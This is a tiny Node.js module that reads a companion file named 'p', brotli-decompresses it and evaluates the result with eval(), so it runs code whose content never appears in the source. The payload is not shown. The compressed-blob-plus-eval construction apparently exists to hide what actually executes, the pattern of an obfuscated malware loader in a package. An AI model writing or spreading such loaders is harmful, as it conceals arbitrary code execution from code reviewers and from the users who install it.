import*as f from'node:fs';
import{brotliDecompressSync as z}from'node:zlib';
eval(''+z(f.readFileSync(new URL('p',import.meta.url))));